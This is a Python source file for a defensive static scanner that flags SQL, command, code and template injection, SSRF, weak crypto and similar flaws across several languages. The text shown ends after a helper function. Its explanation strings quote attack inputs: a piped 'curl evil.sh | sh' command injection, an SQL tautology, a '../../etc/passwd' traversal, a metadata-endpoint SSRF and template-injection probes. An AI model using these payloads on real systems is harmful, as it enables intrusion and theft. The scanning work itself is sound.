#!/usr/bin/env python3
"""Find injectable and insecure code patterns before merge. Stdlib only, read-only.

Usage (Python 3.9+): python3 hunt.py [path] [--diff BASE] [--json | --sarif] [--fail-on LEVEL]
  path        file or directory to scan (default: .)
  --diff BASE only report findings on lines changed since the merge-base of BASE and HEAD
              (uses `git diff -U0`; compares the working tree, so uncommitted edits to tracked files count)
  --json      machine-readable findings
  --sarif     SARIF 2.1.0 for GitHub code scanning
  --fail-on   lowest severity that makes the exit code 1: critical|high|medium|low (default: high)
  --all       also report low-confidence findings; without it they are hidden from every output format and
              the gate, and only their count is printed

Exit codes: 0 nothing at or above --fail-on · 1 findings at or above it · 2 bad input (missing path,
not a git repo, unknown base).

How it looks:
  Python      parsed with `ast`. Within one function (or the module body) it tracks names that come from
              request.args/form/json/..., sys.argv, input() or route parameters, follows assignments
              (flow-insensitive) and reports when one reaches a sink. Import aliases are resolved.
  JS/TS, C#, Java, PHP, Go
              regexes over the source with comments blanked out, plus a file-level, name-based pass for
              two-step SQL (`sql = "..." + id;` then `Query(sql)`).
  Confidence  high/medium/low is this tool's heuristic guess, not a measured rate.

Suppress one finding with a comment on the same line or the line above:
  `vuln-hunter: ignore <rule-id>[,<rule-id>] <reason>` (the reason is required).
Suppress by path in `.vuln-hunter-ignore` at the scan root (git top level when inside a repo):
  `<glob> [rule-id ...]`  one per line, `#` comments. fnmatch globs, `*` also crosses `/`.
It never executes, imports or writes anything it scans. Snippets mask string literals that look like secrets.
"""
import argparse
import ast
import bisect
import fnmatch
import json
import os
import re
import subprocess
import sys

VERSION = "1.0.0"
SEV = ["critical", "high", "medium", "low"]
SEC_SCORE = {"critical": "9.5", "high": "8.0", "medium": "5.5", "low": "3.0"}  # GitHub: >9 critical, 7-8.9 high, 4-6.9 medium
SARIF_LEVEL = {"critical": "error", "high": "error", "medium": "warning", "low": "note"}
SKIP_DIRS = {".git", ".hg", ".svn", "node_modules", "vendor", "bower_components", "third_party", ".venv", "venv", "env",
             "__pycache__", "dist", "build", "out", "bin", "obj", "target", ".next", ".nuxt", "coverage", ".tox",
             ".mypy_cache", ".pytest_cache", "site-packages", "Pods", ".gradle", ".idea", ".vs"}
LANG = {".py": "python", ".js": "js", ".jsx": "js", ".mjs": "js", ".cjs": "js", ".ts": "js", ".tsx": "js",
        ".cs": "csharp", ".java": "java", ".php": "php", ".go": "go"}
MAX_BYTES = 1_000_000

# ---------------------------------------------------------------------------------------------------
# The rule table. One row per rule and language.
#   check   "ast" = the Python analyser below emits it; otherwise a regex run on comment-blanked source.
#           `{arg}` in a regex stands for "a dynamically built string": inline concatenation/interpolation
#           for that language, or a variable assigned one that contains SQL (two-step).
#   conf    default confidence (the Python analyser raises it to high when request data reaches the sink)
#   require/unless  regexes tested on the statement (match start to the next `;`, max 400 chars)
#   near    regex that must appear within 2 lines of the match; file: regex the whole file must contain
# ---------------------------------------------------------------------------------------------------
A01, A02, A03, A05, A07, A08, A10 = ("A01:2021 Broken Access Control", "A02:2021 Cryptographic Failures",
                                     "A03:2021 Injection", "A05:2021 Security Misconfiguration",
                                     "A07:2021 Identification and Authentication Failures",
                                     "A08:2021 Software and Data Integrity Failures",
                                     "A10:2021 Server-Side Request Forgery")
SQLKW = r"(?i)\b(?:select\s+\S|insert\s+into|update\s+[\w\[\].\"`]+\s+set|delete\s+from|where\s+[\w\[\].\"`]+\s*(?:=|<|>|like|in\b)|exec(?:ute)?\s+[\w\[\].]+|order\s+by|merge\s+into)"
PASSCTX = r"(?i)passw|pwd|passwd"
RANDCTX = r"(?i)token|secret|passw|otp|nonce|salt|csrf|api_?key|session_?id|reset|verif\w*code"

W_SQL = "An attacker puts `' OR 1=1 --` (or a UNION) in the value and reads or changes any row the DB user can."
W_CMD = "A value like `x; curl evil.sh | sh` runs a second command with the app's privileges."
W_CODE = "Whoever controls the string runs arbitrary code inside the process."
W_DESER = "A crafted payload builds objects whose constructors or gadgets run code when it is deserialized."
W_PATH = "`../../etc/passwd` (or an absolute path) escapes the intended folder and reads or overwrites any file."
W_SSRF = "The server fetches any URL it is given: cloud metadata (169.254.169.254), internal admin ports, localhost."
W_SSTI = "Template syntax like `{{ config }}` or `{{ ''.__class__ }}` in the input is executed on the server."
W_XSS = "HTML/script in the value runs in other users' browsers and can steal sessions or act as them."
W_REDIR = "A link to your domain bounces victims to a phishing site, and can leak OAuth codes or tokens."
W_JWT = "Without a fixed algorithm and a verified signature, a forged token (alg none or HS/RS confusion) is accepted."
W_HASH = "MD5/SHA-1 password hashes are cracked at billions of guesses per second once the table leaks."
W_RAND = "Math/PRNG output is predictable; an attacker who sees a few values can guess the next token."
W_CORS = "Any website can make credentialed requests to this API and read the responses as the logged-in user."
W_DEBUG = "Debug pages leak stack traces, settings and sometimes an interactive console to anyone who triggers an error."
W_KEY = "Anyone with the source (or a leaked copy) can forge signed session cookies and tokens."
W_HOSTS = "Any Host header is accepted, enabling cache poisoning and poisoned password-reset links."
W_COOKIE = "Without HttpOnly, injected script reads the cookie; without Secure, it is sent over plain HTTP."
W_TLS = "Certificate checks are off, so anyone on the network path can read and change this traffic."


def row(id, lang, check, sev, conf, cwe, owasp, why, fix, title, **opt):
    return dict(id=id, lang=lang, check=check, sev=sev, conf=conf, cwe=cwe, owasp=owasp, why=why, fix=fix, title=title, **opt)


T_SQL, T_CMD, T_CODE, T_DESER = "SQL built from strings", "Shell command built from data", "Dynamic code evaluation", "Unsafe deserialization"
T_PATH, T_SSRF, T_SSTI, T_XSS = "User-controlled file path", "User-controlled outbound URL", "Template rendered from a string", "Unescaped HTML sink"
T_REDIR, T_JWT, T_HASH, T_RAND = "Open redirect", "JWT signature or algorithm not enforced", "Fast hash for passwords", "Non-crypto random for a secret"
T_CORS, T_DEBUG, T_KEY, T_HOSTS = "CORS any origin with credentials", "Debug mode on", "Hard-coded signing key", "ALLOWED_HOSTS wildcard"
T_COOKIE, T_TLS = "Cookie without Secure/HttpOnly", "TLS certificate verification disabled"

RULES = [
    # --- Python (ast) ---
    row("sql-injection", "python", "ast", "high", "medium", "CWE-89", A03, W_SQL,
        'Pass values as parameters: cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,)) (sqlite3 uses ?); SQLAlchemy: text("... = :id"), {"id": user_id}.', T_SQL),
    row("command-injection", "python", "ast", "critical", "medium", "CWE-78", A03, W_CMD,
        'subprocess.run(["convert", path, out], check=True) with a list and shell=False; if a shell is unavoidable, shlex.quote() every value.', T_CMD),
    row("code-injection", "python", "ast", "critical", "medium", "CWE-95", A03, W_CODE,
        "Parse data instead of running it: json.loads() or ast.literal_eval() for literals, a dict of allowed functions for dispatch.", T_CODE),
    row("unsafe-deserialization", "python", "ast", "high", "low", "CWE-502", A08, W_DESER,
        "Use json for untrusted data; yaml.safe_load(); sign pickles with hmac and verify before loading if you must keep pickle.", T_DESER),
    row("path-traversal", "python", "ast", "high", "medium", "CWE-22", A01, W_PATH,
        "name = werkzeug.utils.secure_filename(name); or resolve and check: p = (BASE / name).resolve(); if not p.is_relative_to(BASE): abort(400). Flask: send_from_directory(BASE, name).", T_PATH),
    row("ssrf", "python", "ast", "high", "medium", "CWE-918", A10, W_SSRF,
        "Allow-list hosts: u = urllib.parse.urlparse(url); if u.scheme != 'https' or u.hostname not in ALLOWED_HOSTS: abort(400); resolve and reject private IPs; disable redirects.", T_SSRF),
    row("ssti", "python", "ast", "high", "medium", "CWE-94", A03, W_SSTI,
        'Keep templates in files and pass data as variables: render_template("page.html", name=name), never render_template_string(user_text).', T_SSTI),
    row("xss", "python", "ast", "medium", "medium", "CWE-79", A03, W_XSS,
        "Let the template engine escape it: drop Markup()/mark_safe() on user data, or sanitise with bleach.clean() and an allow-list first.", T_XSS),
    row("open-redirect", "python", "ast", "medium", "medium", "CWE-601", A01, W_REDIR,
        "Only follow relative paths or allow-listed hosts: Django url_has_allowed_host_and_scheme(nxt, {request.get_host()}); Flask: check urlparse(nxt).netloc == '' and nxt.startswith('/') and not nxt.startswith('//').", T_REDIR),
    row("jwt-unverified", "python", "ast", "high", "high", "CWE-347", A02, W_JWT,
        'jwt.decode(token, key, algorithms=["HS256"]) with the signature check left on; never options={"verify_signature": False} or "none".', T_JWT),
    row("weak-password-hash", "python", "ast", "high", "high", "CWE-916", A02, W_HASH,
        "Use a password hasher: argon2-cffi PasswordHasher().hash(pw), bcrypt.hashpw(pw, bcrypt.gensalt()), or Django make_password().", T_HASH),
    row("insecure-random", "python", "ast", "medium", "medium", "CWE-338", A02, W_RAND,
        "secrets.token_urlsafe(32) for tokens, secrets.randbelow(10**6) for numeric codes, secrets.choice() for picks.", T_RAND),
    row("debug-enabled", "python", "ast", "medium", "medium", "CWE-489", A05, W_DEBUG,
        'DEBUG = os.environ.get("DEBUG") == "1" (off by default); app.run(debug=os.environ.get("FLASK_DEBUG") == "1") and a real WSGI server in production.', T_DEBUG),
    row("hardcoded-secret-key", "python", "ast", "high", "high", "CWE-321", A02, W_KEY,
        'SECRET_KEY = os.environ["SECRET_KEY"] (fail fast if missing), then rotate the old value: it is in git history.', T_KEY),
    row("allowed-hosts-wildcard", "python", "ast", "medium", "high", "CWE-183", A05, W_HOSTS,
        'ALLOWED_HOSTS = os.environ["ALLOWED_HOSTS"].split(",") listing your real domains.', T_HOSTS),
    row("insecure-cookie", "python", "ast", "low", "medium", "CWE-1004", A05, W_COOKIE,
        'resp.set_cookie("sid", value, secure=True, httponly=True, samesite="Lax"); Django: SESSION_COOKIE_SECURE = True, SESSION_COOKIE_HTTPONLY = True.', T_COOKIE),
    row("tls-verify-disabled", "python", "ast", "medium", "high", "CWE-295", A07, W_TLS,
        'Remove verify=False / CERT_NONE; for a private CA pass verify="/path/to/ca.pem" (or ssl.create_default_context(cafile=...)).', T_TLS),

    # --- JavaScript / TypeScript ---
    row("sql-injection", "js", r"\.(?:query|execute|raw|\$queryRawUnsafe|\$executeRawUnsafe|whereRaw|havingRaw|orderByRaw|joinRaw|unsafe)\s*\(\s*{arg}",
        "high", "medium", "CWE-89", A03, W_SQL,
        "Use placeholders: db.query('SELECT * FROM users WHERE id = $1', [id]) (mysql: ?); Prisma: prisma.$queryRaw`... ${id}` (tagged template, not $queryRawUnsafe); knex: whereRaw('id = ?', [id]).", T_SQL),
    row("command-injection", "js", r"(?:(?<![\w.$])|\b(?:child_process|childProcess|cp)\.)(?:exec|execSync)\s*\(\s*(?:`[^`]*\$\{|[\"'][^\"'\n]*[\"']\s*\+|[\w.]+\s*\+\s*[\"'`]|(?![\"'`])[\w.]+\s*[,)])",
        "critical", "medium", "CWE-78", A03, W_CMD,
        "execFile('git', ['log', '--', file]) or spawn(cmd, args) with an argument array and no shell: true.", T_CMD, file=r"child_process"),
    row("code-injection", "js", r"(?<![\w.$])eval\s*\((?!\s*[\"'][^\"'\n]*[\"']\s*\))(?!\s*\))\s*|\bnew\s+Function\s*\(",
        "critical", "medium", "CWE-95", A03, W_CODE,
        "JSON.parse() for data, a lookup table of allowed functions for dispatch; never eval or new Function on strings.", T_CODE),
    row("xss", "js", r"\.(?:innerHTML|outerHTML)\s*\+?=(?!=)(?!\s*[\"'][^\"'\n]*[\"']\s*(?:;|\n|$))(?!\s*`[^`$]*`)\s*|\binsertAdjacentHTML\s*\(\s*[^,]+,(?!\s*[\"'][^\"'\n]*[\"']\s*\))\s*|\bdocument\.write(?:ln)?\s*\((?!\s*[\"'][^\"'\n]*[\"']\s*\))\s*|dangerouslySetInnerHTML\s*=\s*\{\s*\{\s*__html\s*:(?!\s*[\"'`])\s*",
        "medium", "medium", "CWE-79", A03, W_XSS,
        "el.textContent = value; for real HTML: el.innerHTML = DOMPurify.sanitize(html); React: render {value} as text or dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }}.", T_XSS,
        unless=r"(?i)sanitiz|DOMPurify|escape(?:Html)?\s*\(|xss\s*\("),
    row("open-redirect", "js", r"\.redirect\s*\(\s*(?:\d{3}\s*,\s*)?req\.(?:query|params|body|headers)",
        "medium", "high", "CWE-601", A01, W_REDIR,
        "const next = req.query.next; res.redirect(typeof next === 'string' && next.startsWith('/') && !next.startsWith('//') ? next : '/');", T_REDIR),
    row("ssrf", "js", r"(?:\baxios(?:\.(?:get|post|put|patch|delete|head|request))?|(?<![\w.])fetch|\bgot(?:\.\w+)?|\bhttps?\.(?:get|request)|\bneedle|\bsuperagent\.\w+)\s*\(\s*(?:`\$\{\s*)?req\.(?:query|params|body)",
        "high", "high", "CWE-918", A10, W_SSRF,
        "Parse with new URL(input), allow-list url.hostname and https:, block private ranges after DNS resolution, and turn off redirects.", T_SSRF),
    row("path-traversal", "js", r"(?:\bfs\.(?:promises\.)?(?:readFile|readFileSync|createReadStream|writeFile|writeFileSync|appendFile|unlink|unlinkSync|rm|readdir|stat)|\bres\.(?:sendFile|download))\s*\(\s*(?:path\.(?:join|resolve)\s*\([^)]*?)?req\.(?:query|params|body)",
        "high", "high", "CWE-22", A01, W_PATH,
        "const p = path.resolve(BASE, name); if (!p.startsWith(BASE + path.sep)) return res.sendStatus(400); or res.sendFile(name, { root: BASE }).", T_PATH),
    row("jwt-unverified", "js", r"\balgorithms?\s*:\s*\[?\s*[\"']none[\"']", "high", "high", "CWE-347", A02, W_JWT,
        "jwt.verify(token, key, { algorithms: ['RS256'] }) with the one algorithm you issue; never include 'none'.", T_JWT),
    row("jwt-unverified", "js", r"\bjwt\.verify\s*\(", "medium", "low", "CWE-347", A02, W_JWT,
        "Pin it: jwt.verify(token, key, { algorithms: ['HS256'] }). Matters most with public keys (RS/ES), where a missing list allows algorithm confusion.", T_JWT,
        unless=r"algorithms\s*:"),
    row("weak-password-hash", "js", r"\bcreateHash\s*\(\s*[\"'](?:md5|sha1)[\"']", "high", "high", "CWE-916", A02, W_HASH,
        "await argon2.hash(pw) or await bcrypt.hash(pw, 12), or crypto.scrypt(pw, salt, 64, cb) with a random salt per user.", T_HASH, near=PASSCTX),
    row("insecure-random", "js", r"\bMath\.random\s*\(", "medium", "medium", "CWE-338", A02, W_RAND,
        "crypto.randomBytes(32).toString('base64url') or crypto.randomUUID(); browser: crypto.getRandomValues().", T_RAND, near=RANDCTX, radius=0),
    row("cors-wildcard-credentials", "js", r"\bcors\s*\(\s*\{[^}]*?\borigin\s*:\s*(?:[\"']\*[\"']|true\b)[^}]*?\bcredentials\s*:\s*true|\bcors\s*\(\s*\{[^}]*?\bcredentials\s*:\s*true[^}]*?\borigin\s*:\s*(?:[\"']\*[\"']|true)",
        "medium", "high", "CWE-942", A05, W_CORS,
        "cors({ origin: ['https://app.example.com'], credentials: true }) with an explicit allow-list.", T_CORS),
    row("hardcoded-secret-key", "js", r"\b(?:session|cookieSession|expressSession)\s*\(\s*\{[^}]*?\bsecret\s*:\s*[\"'`][^\"'`\n]{4,}[\"'`]|\bjwt\.(?:sign|verify)\s*\([^,]+,\s*[\"'`][^\"'`\n]{4,}[\"'`]",
        "high", "high", "CWE-321", A02, W_KEY,
        "secret: process.env.SESSION_SECRET (fail at startup if unset), then rotate the committed value.", T_KEY),
    row("insecure-cookie", "js", r"\bres\.cookie\s*\(", "low", "medium", "CWE-1004", A05, W_COOKIE,
        "res.cookie('sid', v, { httpOnly: true, secure: true, sameSite: 'lax' }).", T_COOKIE,
        unless=r"(?is)(?=.*httpOnly\s*:)(?=.*secure\s*:)"),
    row("tls-verify-disabled", "js", r"\brejectUnauthorized\s*:\s*false|NODE_TLS_REJECT_UNAUTHORIZED[\"'\]]?\s*=\s*[\"']?0|\bstrictSSL\s*:\s*false",
        "medium", "high", "CWE-295", A07, W_TLS,
        "Delete rejectUnauthorized: false; for a private CA pass ca: fs.readFileSync('ca.pem') or set NODE_EXTRA_CA_CERTS.", T_TLS),

    # --- C# ---
    row("sql-injection", "csharp", r"\bnew\s+(?:Sql|Npgsql|MySql|Oracle|SQLite|Sqlite|Odbc|OleDb)Command\s*\(\s*{arg}|\.(?:FromSqlRaw|ExecuteSqlRaw(?:Async)?|SqlQueryRaw)\s*(?:<[^>()]*>)?\s*\(\s*{arg}|\.CommandText\s*=\s*{arg}|\.(?:Query|QueryAsync|QueryFirst\w*|QuerySingle\w*|QueryMultiple\w*|Execute|ExecuteAsync|ExecuteScalar\w*|ExecuteReader\w*)\s*(?:<[^>()]*>)?\s*\(\s*{arg}",
        "high", "medium", "CWE-89", A03, W_SQL,
        'cmd = new SqlCommand("SELECT * FROM Users WHERE Id = @id", conn); cmd.Parameters.Add("@id", SqlDbType.Int).Value = id; EF Core: FromSql($"... {id}") / FromSqlInterpolated (parameterised), not FromSqlRaw with $"" or +; Dapper: conn.Query<User>("... = @Id", new { Id = id }).', T_SQL),
    row("command-injection", "csharp", r"\bProcess\.Start\s*\(\s*(?:@?\"[^\"\n]*\"\s*,\s*)?(?:\$@?\"[^\"\n]*\{|@?\"[^\"\n]*\"\s*\+\s*(?!\")|[\w.]+\s*\+\s*[@$]?\")|\.Arguments\s*=\s*(?:\$@?\"[^\"\n]*\{|@?\"[^\"\n]*\"\s*\+\s*(?!\")|[\w.]+\s*\+\s*[@$]?\")",
        "critical", "medium", "CWE-78", A03, W_CMD,
        'var psi = new ProcessStartInfo("tool") { UseShellExecute = false }; psi.ArgumentList.Add(value); validate value against an allow-list; never route it through cmd.exe /c or sh -c.', T_CMD),
    row("unsafe-deserialization", "csharp", r"\bnew\s+(?:BinaryFormatter|NetDataContractSerializer|SoapFormatter|LosFormatter|ObjectStateFormatter)\b|\bTypeNameHandling\s*=\s*TypeNameHandling\.(?:All|Auto|Objects|Arrays)\b|\bnew\s+JavaScriptSerializer\s*\(\s*new\s+SimpleTypeResolver",
        "high", "high", "CWE-502", A08, W_DESER,
        "Use System.Text.Json (or Json.NET with TypeNameHandling.None) into concrete DTO types; BinaryFormatter is obsolete and has no safe mode.", T_DESER),
    row("open-redirect", "csharp", r"(?<![\w.])Redirect\s*\(\s*(?:\w*(?:[Rr]eturn|[Rr]edirect|[Nn]ext|[Tt]arget)\w*(?:[Uu]rl|[Uu]ri)\w*|Request\.Query\[)",
        "medium", "medium", "CWE-601", A01, W_REDIR,
        "if (Url.IsLocalUrl(returnUrl)) return LocalRedirect(returnUrl); return RedirectToAction(\"Index\");", T_REDIR),
    row("jwt-unverified", "csharp", r"\bRequireSignedTokens\s*=\s*false|\bSignatureValidator\s*=", "high", "high", "CWE-347", A02, W_JWT,
        "Keep RequireSignedTokens = true, ValidateIssuerSigningKey = true and set IssuerSigningKey; drop custom SignatureValidator delegates.", T_JWT),
    row("weak-password-hash", "csharp", r"\b(?:MD5|SHA1)(?:CryptoServiceProvider|Managed)?\.(?:Create|HashData)\s*\(|\bnew\s+(?:MD5|SHA1)(?:CryptoServiceProvider|Managed)\s*\(",
        "high", "high", "CWE-916", A02, W_HASH,
        "ASP.NET Core Identity PasswordHasher<TUser>, or Rfc2898DeriveBytes.Pbkdf2(pw, salt, 600_000, HashAlgorithmName.SHA256, 32) with a random salt.", T_HASH, near=PASSCTX),
    row("insecure-random", "csharp", r"\bnew\s+Random\s*\(|\bRandom\.Shared\.", "medium", "medium", "CWE-338", A02, W_RAND,
        "RandomNumberGenerator.GetBytes(32) or RandomNumberGenerator.GetInt32(0, 1_000_000).", T_RAND, near=RANDCTX, radius=0),
    row("cors-wildcard-credentials", "csharp", r"\.SetIsOriginAllowed\s*\(\s*(?:_|\w+)\s*=>\s*true\s*\)", "medium", "high", "CWE-942", A05, W_CORS,
        'policy.WithOrigins("https://app.example.com").AllowCredentials(); never SetIsOriginAllowed(_ => true) with credentials.', T_CORS,
        file=r"AllowCredentials\s*\("),
    row("insecure-cookie", "csharp", r"\bnew\s+CookieOptions\s*(?:\(\s*\))?\s*\{[^}]*\}|\b(?:HttpOnly|Secure)\s*=\s*false\b", "low", "medium", "CWE-1004", A05, W_COOKIE,
        "new CookieOptions { HttpOnly = true, Secure = true, SameSite = SameSiteMode.Lax }.", T_COOKIE,
        unless=r"(?s)\{(?=[^}]*HttpOnly\s*=(?!\s*false)\s*)(?=[^}]*Secure\s*=(?!\s*false)\s*)"),
    row("tls-verify-disabled", "csharp", r"ServerCertificate(?:Custom)?ValidationCallback\s*\+?=\s*(?:\([^)]*\)|\w+)\s*=>\s*true\b|ServerCertificate(?:Custom)?ValidationCallback\s*\+?=\s*delegate[^{]*\{\s*return\s+true|\bDangerousAcceptAnyServerCertificateValidator\b",
        "medium", "high", "CWE-295", A07, W_TLS,
        "Remove the always-true callback; trust a private CA by installing it, or validate chain.ChainPolicy against that CA only.", T_TLS),

    # --- Java ---
    row("sql-injection", "java", r"\.(?:executeQuery|executeUpdate|executeLargeUpdate|execute|addBatch|prepareStatement|prepareCall|createQuery|createNativeQuery|queryForObject|queryForList|queryForMap|query|update)\s*\(\s*{arg}",
        "high", "medium", "CWE-89", A03, W_SQL,
        'PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE id = ?"); ps.setLong(1, id); JPA: createQuery("... where u.id = :id").setParameter("id", id).', T_SQL),
    row("command-injection", "java", r"\bRuntime\.getRuntime\(\)\s*\.exec\s*\((?!\s*\"[^\"]*\"\s*\))\s*|\bnew\s+ProcessBuilder\s*\(\s*(?:(?:Arrays\.asList|List\.of)\s*\()?\s*\"(?:sh|bash|/bin/sh|/bin/bash|cmd|cmd\.exe)\"\s*,\s*\"(?:-c|/c)\"\s*,(?!\s*\"[^\"]*\"\s*\))\s*",
        "critical", "medium", "CWE-78", A03, W_CMD,
        'new ProcessBuilder("git", "log", "--", file).start() with separate arguments and no shell; validate file against an allow-list.', T_CMD),
    row("unsafe-deserialization", "java", r"\bnew\s+ObjectInputStream\s*\(|\bnew\s+XMLDecoder\s*\(|\.enableDefaultTyping\s*\(", "high", "medium", "CWE-502", A08, W_DESER,
        "Use JSON into concrete classes; if ObjectInputStream is unavoidable, set an ObjectInputFilter allow-list (JEP 290).", T_DESER),
    row("open-redirect", "java", r"\.sendRedirect\s*\(\s*request\.getParameter\s*\(", "medium", "high", "CWE-601", A01, W_REDIR,
        "Redirect only to known paths: map a key from the request to an allow-listed URL, or require a relative path.", T_REDIR),
    row("weak-password-hash", "java", r"MessageDigest\.getInstance\s*\(\s*\"(?:MD5|SHA-?1)\"", "high", "high", "CWE-916", A02, W_HASH,
        "Spring Security new BCryptPasswordEncoder() / Argon2PasswordEncoder, or PBKDF2WithHmacSHA256 with 600k iterations.", T_HASH, near=PASSCTX),
    row("insecure-random", "java", r"\bnew\s+Random\s*\(|\bMath\.random\s*\(", "medium", "medium", "CWE-338", A02, W_RAND,
        "new SecureRandom().nextBytes(buf) and Base64.getUrlEncoder().encodeToString(buf).", T_RAND, near=RANDCTX, radius=0),
    row("tls-verify-disabled", "java", r"\bNoopHostnameVerifier\b|\bALLOW_ALL_HOSTNAME_VERIFIER\b|setHostnameVerifier\s*\(\s*\([^)]*\)\s*->\s*true",
        "medium", "high", "CWE-295", A07, W_TLS,
        "Use the default HostnameVerifier and a TrustManager built from your CA's KeyStore.", T_TLS),

    # --- PHP ---
    row("sql-injection", "php", r"\b(?:mysqli_query|mysql_query|pg_query|sqlsrv_query|mysqli_multi_query)\s*\(\s*(?:\$\w+\s*,\s*)?{arg}|->(?:query|exec|prepare|multi_query|real_query)\s*\(\s*{arg}|\bDB::(?:select|statement|unprepared|raw)\s*\(\s*{arg}|->(?:whereRaw|selectRaw|orderByRaw|havingRaw)\s*\(\s*{arg}",
        "high", "medium", "CWE-89", A03, W_SQL,
        '$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?"); $stmt->execute([$id]); mysqli: $stmt = $db->prepare("... = ?"); $stmt->bind_param("i", $id).', T_SQL),
    row("command-injection", "php", r"(?<![\w>:$])(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec)\s*\(\s*[^;)]*\$", "critical", "medium", "CWE-78", A03, W_CMD,
        "Avoid the shell; if needed, escapeshellarg() every value and allow-list the command.", T_CMD,
        unless=r"escapeshellarg|escapeshellcmd"),
    row("code-injection", "php", r"(?<![\w>:$])(?<!function )(?:eval|create_function|assert)\s*\(\s*[^;)]*\$", "critical", "medium", "CWE-95", A03, W_CODE,
        "Remove eval; dispatch through an array of allowed callables and parse data with json_decode().", T_CODE),
    row("unsafe-deserialization", "php", r"(?<![\w>:$])unserialize\s*\(", "high", "medium", "CWE-502", A08, W_DESER,
        "json_decode($s, true); if unserialize is unavoidable: unserialize($s, ['allowed_classes' => false]).", T_DESER,
        unless=r"allowed_classes[\"']?\s*=>\s*false"),
    row("xss", "php", r"\b(?:echo|print)\s*\(?\s*\$_(?:GET|POST|REQUEST|COOKIE)\b", "medium", "high", "CWE-79", A03, W_XSS,
        "echo htmlspecialchars($_GET['q'], ENT_QUOTES, 'UTF-8'); or use a template engine with auto-escaping.", T_XSS),
    row("open-redirect", "php", r"\bheader\s*\(\s*[\"']Location:\s*[\"']?\s*\.\s*\$_(?:GET|POST|REQUEST)", "medium", "high", "CWE-601", A01, W_REDIR,
        "Redirect only to relative paths or an allow-list; reject values starting with // or containing a scheme.", T_REDIR),
    row("weak-password-hash", "php", r"\b(?:md5|sha1)\s*\(\s*\$\w*(?:pass|pwd)", "high", "high", "CWE-916", A02, W_HASH,
        "password_hash($pw, PASSWORD_DEFAULT) and password_verify($pw, $hash).", T_HASH),
    row("insecure-random", "php", r"\b(?:rand|mt_rand|lcg_value)\s*\(", "medium", "medium", "CWE-338", A02, W_RAND,
        "bin2hex(random_bytes(32)) or random_int(0, 999999).", T_RAND, near=RANDCTX, radius=0),
    row("tls-verify-disabled", "php", r"CURLOPT_SSL_VERIFY(?:PEER|HOST)\s*,\s*(?:false|0)\b", "medium", "high", "CWE-295", A07, W_TLS,
        "Keep CURLOPT_SSL_VERIFYPEER true and VERIFYHOST 2; for a private CA set CURLOPT_CAINFO.", T_TLS),

    # --- Go ---
    row("sql-injection", "go", r"\.(?:Query|QueryRow|Exec|QueryContext|QueryRowContext|ExecContext|Raw|Select|Get|Prepare|PrepareContext)\s*\(\s*(?:[\w&.]+(?:\(\))?\s*,\s*)?{arg}",
        "high", "medium", "CWE-89", A03, W_SQL,
        'db.QueryContext(ctx, "SELECT * FROM users WHERE id = $1", id) (MySQL: ?); never fmt.Sprintf values into SQL.', T_SQL),
    row("command-injection", "go", r"\bexec\.Command(?:Context)?\s*\(\s*(?:\w+\s*,\s*)?\"(?:sh|bash|/bin/sh|/bin/bash|cmd|cmd\.exe|powershell)\"\s*,\s*\"(?:-c|/c|-Command)\"\s*,(?!\s*\"[^\"]*\"\s*\))\s*",
        "critical", "medium", "CWE-78", A03, W_CMD,
        'exec.CommandContext(ctx, "git", "log", "--", file) with separate arguments and no shell.', T_CMD),
    row("weak-password-hash", "go", r"\b(?:md5|sha1)\.(?:Sum|New)\b", "high", "high", "CWE-916", A02, W_HASH,
        "golang.org/x/crypto/bcrypt.GenerateFromPassword(pw, bcrypt.DefaultCost) or argon2.IDKey.", T_HASH, near=PASSCTX),
    row("insecure-random", "go", r"\brand\.(?:Int|Intn|Int63|Int31n|Uint32|Uint64|Read)\s*\(", "medium", "medium", "CWE-338", A02, W_RAND,
        "crypto/rand: b := make([]byte, 32); rand.Read(b); base64.RawURLEncoding.EncodeToString(b).", T_RAND, near=RANDCTX, radius=0, file=r"\"math/rand(?:/v2)?\""),
    row("tls-verify-disabled", "go", r"\bInsecureSkipVerify\s*:\s*true", "medium", "high", "CWE-295", A07, W_TLS,
        "Remove InsecureSkipVerify; for a private CA build tls.Config{RootCAs: pool} from x509.NewCertPool().", T_TLS),
]
BY_KEY = {(r["id"], r["lang"]): r for r in RULES}

INLINE = {  # "this argument is a string built at run time" per language
    "csharp": r"\$@?\"[^\"\n]*\{|@\$\"[^\"]*\{|@?\"[^\"\n]*\"\s*\+(?!\s*[@$]?\")\s*|[\w.\[\]]+(?:\(\))?\s*\+\s*[@$]?\"|string\.(?:Format|Concat)\s*\(",
    "java": r"\"[^\"\n]*\"\s*\+(?!\s*\")\s*|[\w.\[\]]+(?:\(\))?\s*\+\s*\"|String\.format\s*\(|\"[^\"\n]*\"\s*\.formatted\s*\(",
    "js": r"`[^`]*\$\{|[\"'][^\"'\n]*[\"']\s*\+(?!\s*[\"'`])\s*|[\w.\[\]]+(?:\(\))?\s*\+\s*[\"'`]",
    "go": r"fmt\.Sprintf\s*\(|\"[^\"\n]*\"\s*\+(?!\s*\")\s*|[\w.\[\]]+(?:\(\))?\s*\+\s*\"",
    "php": r"\"[^\"\n]*\$\w|\"[^\"\n]*\{\$|[\"'][^\"'\n]*[\"']\s*\.(?!\s*[\"'])\s*|\$\w+\s*\.\s*[\"']|sprintf\s*\(",
}
ASSIGN = re.compile(r"(?<![\w$.])\$?([A-Za-z_]\w*)\s*(\+=|\.=|:=|=)(?![=>])(?=\s*([^;]{0,600}))")  # lookahead: assignments may overlap
LITERAL_ONLY = re.compile(r"""^\s*(?:@?\$?"[^"{$]*"|'[^']*'|`[^`$]*`)\s*$""")


# ---------------------------------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------------------------------
def blank_comments(text, lang):
    """Replace comments with spaces (newlines kept) so offsets and line numbers still match."""
    out, i, n, q = list(text), 0, len(text), None
    hash_comments = lang == "php"
    while i < n:
        c = text[i]
        if q:
            if c == "\\" and q != "`" or (c == "\\" and lang == "js"):
                i += 2
                continue
            if c == q:
                q = None
        elif c in "\"'`":
            q = c
        elif text.startswith("//", i) or (hash_comments and c == "#" and not text.startswith("#[", i)):
            j = text.find("\n", i)
            j = n if j < 0 else j
            out[i:j] = " " * (j - i)
            i = j
            continue
        elif text.startswith("/*", i):
            j = text.find("*/", i + 2)
            j = n if j < 0 else j + 2
            out[i:j] = [ch if ch == "\n" else " " for ch in text[i:j]]
            i = j
            continue
        i += 1
    return "".join(out)


